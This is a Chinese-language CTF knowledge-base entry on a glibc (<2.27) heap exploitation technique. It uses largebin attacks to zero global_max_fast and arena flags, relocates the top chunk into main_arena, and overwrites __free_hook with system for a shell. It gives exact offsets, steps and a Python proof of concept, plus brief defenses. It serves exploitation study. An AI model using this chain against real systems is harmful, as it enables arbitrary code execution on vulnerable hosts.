---
id: binary-pwn-heap-malloc-init-state-attack-arena-top-hooks
title: malloc_init_state 攻击：清零 global_max_fast 与 arena flags 触发重初始化，top 落入 main_arena 后连续分配打 __free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: malloc-init-state-reinit-top-in-arena
tags:
- pwn
- heap
- glibc
- malloc-init-state
- global-max-fast
- malloc-consolidate
- last-remainder
- largebin-attack
- free-hook
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: glibc < 2.27（原文：glibc-2.27 起 malloc_consolidate 不再调用 malloc_init_state，该方法失效）
verification:
  verified_by: V1143
  verified_at: '2026-12-13T10:06:06+08:00'
  notes: 已对照原文与 16 张 pwndbg 截图核对；global_max_fast 与 flags 清零偏移、perturb_byte 四次逐字节清除、top 落入 main_arena 与 free_hook 落点计算均一致；版本边界 < 2.27 原文明确；本机未复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-malloc-init-state-attack-arena-top-hooks/
draft: false
kb_aliases:
- malloc_init_state_attack
- global_max_fast 清零
- top 指向 unsorted_chunks
- main_arena 内分配
- last_remainder 预置
- largebin 写 0
- perturb_byte 清除
---

## 一句话结论

在 glibc < 2.27 中，`malloc_consolidate` 用 `get_max_fast()==0` 判断分配器未初始化，此时会调用 `malloc_init_state(main_arena)` 把 `top` 重设为 `bin_at(av,1)=&av->bins[0]-0x10`；由于该位置紧邻 `last_remainder`，预先让它持有一个堆指针就能得到尺寸极大的假 top。用任意写把 `global_max_fast` 与 `main_arena.flags` 的低位清零并触发一次大块 `malloc`，即可让后续分配从 libc 的 `main_arena` 内部向下“增长”，最终分配到 `__free_hook` 并写入 `system`。

## 原理

- **触发条件在 malloc_consolidate**：`_int_malloc` 处理非 smallbin 范围请求时执行 `if (have_fastchunks(av)) malloc_consolidate(av);`。旧版 glibc 中 `have_fastchunks(M)` 的语义是反的：`(flags & FASTCHUNKS_BIT) == 0` 才为真，所以要让 `main_arena.flags` 的最低位为 0；同时 `global_max_fast` 必须为 0（默认 0x80），`malloc_consolidate` 才会走 `else { malloc_init_state(av); }` 分支。
- **malloc_init_state 把 top 放进 arena**：它重设所有 bins、恢复 `global_max_fast = DEFAULT_MXFAST`、置 `flags |= FASTCHUNKS_BIT`，并执行 `av->top = initial_top(av) = unsorted_chunks(av) = bin_at(av,1) = &av->bins[0]-0x10`。`struct malloc_state` 中 `top`、`last_remainder`、`bins` 依次排列，因此 `top->size` 字段（top+8）恰好落在 `av->last_remainder` 上——`last_remainder` 的值就是假 top 的 size。
- **预置 last_remainder**：先 free 一个 0x210 的 smallbin 块使其进入 unsorted，再申请 0x100：该块先被归入 smallbin，随后因无精确匹配而被切割，剩余 0x100 块回到 unsorted 并成为 `last_remainder`（heap 指针，数值巨大）。这样假 top 的 size 极大，后续 malloc 可以一路“吃掉” arena。
- **用 largebin attack 写 0**：目标是 `global_max_fast`（0x80 只有最低字节非零）。largebin 插入时 `victim->bk_nextsize->fd_nextsize = victim` 会把一个堆指针（`0x0000_55xx_xxxx_xxxx`，高两字节为 00）写到 `bk_nextsize+0x20`。设 `bk_nextsize = &global_max_fast - 0x20 - 6`，8 字节写落在 `global_max_fast-6`，尾部两个 00 正好清除 `global_max_fast` 的低两字节。libc/heap 地址高位为 00 是该写法的前提。
- **perturb_byte 副作用**：`global_max_fast-4` 在目标 libc 中正好是 `perturb_byte`，第一次 largebin 写会把它的低字节覆盖成堆指针片段（非 0）。`alloc_perturb` 在返回堆块时若 `perturb_byte != 0` 会 `memset(p, perturb_byte^0xff, n)`，申请到 arena 内存后会把 main_arena 清坏导致崩溃；因此要用同样手法把 `bk_nextsize` 每次左移 1（`-0x20-7-i`，i=0..3），借指针尾部的 00 00 逐字节把 4 字节的 `perturb_byte` 清零。
- **清 flags 并触发**：再用一次 largebin attack，`bk_nextsize = &main_arena + 4 - 0x20 - 6`，把 `main_arena.flags` 低两字节清 0（have_fastchunks 为真）；随后申请一个非 smallbin 范围的大块，进入 `malloc_consolidate → malloc_init_state`，top 被搬到 arena 内部。
- **从 arena 内部打 hook**：此后 top 位于 libc 中 `&main_arena` 附近，size 是巨大的 last_remainder 值；按 `&__free_hook - top` 计算申请大小让 top 下移到 `__free_hook` 前，再正常申请一块覆盖 `__free_hook`，写入 `system`，最后 free 一个内容为 `/bin/sh` 的块即触发 `system("/bin/sh")`。
- **版本边界**：glibc 2.27 起 `malloc_consolidate` 不再调用 `malloc_init_state`，本链失效；`__free_hook` 在新版 glibc 也已被移除。

## 触发条件

- 目标 glibc 版本 < 2.27（存在 `malloc_consolidate → malloc_init_state` 回退分支，且 `have_fastchunks` 为反逻辑）。
- 具备 UAF/堆溢出等编辑已释放块的能力，可布置 largebin 块的 `bk_nextsize` 并重复触发 largebin 插入。
- 能泄露 libc 基址与 heap 基址（unsorted bin 的 fd/bk、堆块残留指针等）。
- `global_max_fast` 初始为默认 0x80；若已被其他攻击改动需重新计算写入偏移。

## 利用步骤

1. 预置 `last_remainder`：`add(0,0x200); add(1,0x200); free(0); add(0,0x100)`，0x210 块被切出 0x100 余块，`last_remainder` 指向该 heap 地址；随后清空堆块。
2. 布局 largebin（如 0x430/0x420 块）并 free 到 unsorted，`show` 泄露 libc；通过堆块残留指针泄露 heap。
3. 触发一次 largebin 插入（申请 0x500 大块），把 `bk_nextsize` 设为 `&global_max_fast-0x20-6`，清除 `global_max_fast`。
4. 观察到 `perturb_byte` 被写坏后，循环 4 次：重建 largebin 块 → 设 `bk_nextsize = &global_max_fast-0x20-7-i` → free → 大块申请触发插入；每轮后恢复被破坏的 fd/bk 链。
5. 再次 largebin attack 把 `bk_nextsize` 设为 `&main_arena+4-0x20-6`，清除 flags 低位。
6. 申请大块触发 `malloc_consolidate → malloc_init_state`；此时 `main_arena.top` 落入 arena 内部，`last_remainder` 提供巨大 size。
7. 按 `&__free_hook - top` 计算申请大小（本题 `0x2130-0x510-0x10`），让下一次申请落在 `__free_hook`；写入 `system`，free 内容为 `/bin/sh` 的块 getshell。

## PoC

```python
# 伪代码：菜单堆 add/free/edit/show，存在 UAF（free 不清指针）
add(0, 0x200); add(1, 0x200)
free(0); add(0, 0x100)          # smallbin 切割 → last_remainder = 0x100 余块(heap 指针)
free(0); free(1)

add(0, 0x428); add(1, 0x10); add(2, 0x418); add(3, 0x10)
free(0); show(0)                # unsorted bin 泄 libc
libc.address = leak_libc() - 0x39bb78

# 清 global_max_fast：largebin 插入写落在 global_max_fast-6，尾部 00 00 清 0x80
add(10, 0x500)
edit_uaf(0, p64(0) * 3 + p64(libc.sym["global_max_fast"] - 0x20 - 6))
free(2); add(10, 0x500)

# 清被写坏的 perturb_byte（4 字节，逐次左移 1）
for i in range(4):
    add(2, 0x418)
    edit_uaf(0, p64(0) * 3 + p64(libc.sym["global_max_fast"] - 0x20 - 7 - i))
    free(2); add(10, 0x500)
    restore_bin_links()         # 还原被 largebin attack 破坏的 fd/bk/fd_nextsize

# 清 main_arena.flags 低位（旧版 have_fastchunks 反逻辑）
add(2, 0x418)
edit_uaf(0, p64(0) * 3 + p64(libc.sym["main_arena"] + 4 - 0x20 - 6))
free(2); add(10, 0x500)

# 触发 malloc_consolidate → malloc_init_state，top 落到 &bins[0]-0x10
add(10, 0x2130 - 0x510 - 0x10)
add(0, 0x500)
edit(0, p64(libc.sym["system"]))   # 覆盖 __free_hook
edit(10, b"/bin/sh")
free(10)                           # system("/bin/sh")
```

说明：偏移 `0x39bb78`、`0x2130-0x510-0x10` 与目标 libc 布局相关，需按 `&__free_hook - &main_arena` 重新计算；`restore_bin_links` 的具体值由 heap 基址推导。本机未复跑原题，结构照原文 exp 与 pwndbg 截图核对。

## 变体与关联

- 变体：用 unsorted bin attack 也能写指针，但会破坏 unsorted 链、影响后续 `malloc_consolidate`，本题选择 largebin attack。
- 变体：另一种写 0 原语是 `memset`/直接任意写；只有 largebin 写指针高位 00 的技巧无需先有任意写。
- 关联：[[binary-pwn-heap-house-of-force-topchunk-to-malloc-hook]]（改 top chunk size 后任意大小申请挪 top 到 __malloc_hook）、[[binary-pwn-heap-largebin-attack-glibc231-middle-insert-checks]]、[[binary-pwn-heap-largebin-attack-version-diff-smaller-insert-bypass]]（largebin 插入机制）、[[binary-pwn-heap-house-of-husk-printf-arginfo-table-global-max-fast-onegadget]]（放大 global_max_fast 的另一方向利用）。
- 边界：glibc ≥2.27 不存在该回退分支；新版 `have_fastchunks` 语义与 hook 均已变化；没有 UAF/可控 `bk_nextsize` 时无法布置写原语。

## 检测与防御

- 升级 glibc 到移除该分支的版本（2.27+），并注意新版 `malloc_consolidate` 行为差异；新工程同时避免 `__free_hook` 依赖。
- 堆实现审计：free 后清空指针、edit 校验下标与长度；监控对 `global_max_fast`、`perturb_byte`、`main_arena.flags` 等全局/arena 字段的可疑写入。
- 加固：启用 tcache/GLIBC_TUNABLES 安全项、Full RELRO/Canary/PIE 只是基础，堆漏洞本身需从 UAF/溢出源头消除。
